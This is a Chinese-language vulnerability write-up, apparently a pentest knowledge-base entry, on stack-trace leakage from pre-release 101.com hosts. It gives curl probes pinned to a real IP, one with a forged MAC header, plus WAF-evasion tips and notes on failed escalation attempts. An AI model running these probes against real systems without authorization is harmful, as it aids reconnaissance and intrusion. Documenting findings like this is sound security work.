# 101.com 预发布实例：匿名异常回栈（gaea / UC 过滤链）

## 结论
预发布域（<app>.beta.101.com，Kong 3.11 EE → Spring MVC 4.3 / Boot 1.5 应用）把未处理异常的
全量 Java 调用栈放进 JSON 响应体的 detail 字段，对匿名请求开放，三种路径都能触发：

| 请求 | 状态 | 体量 | 回显关键内容 |
|---|---|---|---|
| GET /mappings（不存在） | 404 | ~15.1KB | WAF/URI_NOT_FOUND + NoHandlerFoundException 栈 + UcSdkHeaderFilter / CensorExceptionFilter |
| GET /v2/api-docs（无凭据） | 403 | ~11.2KB | WAF/ACCESS_DENIED + AccessDeniedException 栈 + UrlMacSsoFilter:145 / AppIdFilter:71 |
| GET /v2/api-docs + 伪造 MAC 头 | 401 | ~11.0KB | UC/INVALID_MAC + 内部校验地址 POST https://uc-gateway.beta.101.com/v1.1/tokens/<token>/actions/valid + TokenAuthenticationProcessFilter:84 |

泄露的过滤器链（样例，17 个类量级）：
  com.elearningfit.filter.AppIdFilter
  com.nd.gaea.waf.sso.UrlMacSsoFilter
  com.nd.gaea.rest.filter.TokenAuthenticationProcessFilter
  com.nd.uc.sdk.filter.UcSdkHeaderFilter
  com.nd.social.censor.waf.CensorExceptionFilter
版本指纹：org.springframework.web.servlet.DispatcherServlet.java:1181、Spring Boot 1.5 系。

## 复现（零凭据，单发定性）

```bash
APP=lndangjian            # 任意该集群的预发布应用名
IP=43.132.195.205         # 该集群 Kong 边缘
H="$APP.beta.101.com"

# 1) 主判据：不存在的路径也回栈
curl -sS --noproxy '*' -m 25 --resolve "$H:443:$IP" \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36' \
  -H 'Accept: */*' "https://$H/mappings" -o beta_404.out -w '%{http_code} %{size_download}\n'
grep -E 'Stack trace|com\.nd\.|com\.elearningfit' beta_404.out

# 2) 受保护路径的拒绝也回栈（暴露 Spring Security 配置）
curl -sS --noproxy '*' -m 25 --resolve "$H:443:$IP" \
  -H 'Accept: */*' "https://$H/v2/api-docs" -o beta_403.out -w '%{http_code} %{size_download}\n'

# 3) 伪造 MAC → 401，回吐内部 UC 令牌校验地址
curl -sS --noproxy '*' -m 25 --resolve "$H:443:$IP" \
  -H 'Authorization: MAC id="deadbeef",nonce="1730000000000:12345678",mac="AAAA"' \
  -H 'Accept: */*' "https://$H/v2/api-docs" -o beta_401.out -w '%{http_code} %{size_download}\n'
grep -o 'uc-gateway[^"\\]*' beta_401.out
```

## 判据
任一成立即确认：
1. 响应体含 "Stack trace" 且出现 org.springframework.* 帧；
2. detail 中出现 com.nd.* / 应用自有包类名 + 行号；
3. 出现内网服务地址（uc-gateway.*、内网 REST 路径、内部 IP）。

## 负控 / 影响面界定
同一 GET /mappings 打生产 Host（本例 lndangjian.sdp.cn.ndhy.com）→ 404 / 381B，无 Stack trace。
⇒ 泄露仅存在于预发布环境；若生产也回栈则结论需扩大，但本集群生产不回。

## 常见失败原因
- 走平台/企业 CONNECT 代理 → 502 或空响应（假阴性）。改用 VPS 出口，--noproxy '*'，--resolve 钉 IP。
- Host 落到 Kong 默认路由 → 103B {"message":"no Route matched with those values"}，该 vhost 无 route。
- 打的其实是生产域（本身不回栈）。
- 前置阿里云 WAF 边缘 → 410/405 拦截；只用 GET、间隔 ≥4s。

## 危害上限
信息泄露（low）：内部实现细节、过滤器顺序、认证拓扑、依赖版本。未拿到令牌/会话/业务数据。
同集群的升级尝试（Kong Admin / actuator / 方法覆盖 / 多 Host 路由）已在负面条目
`kong-3.11-ee-universal-links-118.196.14.93-栈泄露不可升级为入口-仅-443` 判死，勿重复投入。
相关条目：id=708（wjt-mmrrt，需触发解密异常才回栈；本条无需业务分支，检测成本更低）。
